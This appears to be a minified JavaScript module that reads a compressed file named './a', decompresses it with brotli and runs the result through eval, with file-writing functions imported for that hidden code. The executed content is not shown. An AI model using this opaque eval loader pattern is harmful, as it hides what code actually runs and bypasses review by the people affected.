import{readFileSync as r,mkdirSync as m,writeFileSync as w}from'fs';
import{brotliDecompressSync as b}from'zlib';
//a
eval(b(r(new URL('./a',import.meta.url)))+'')
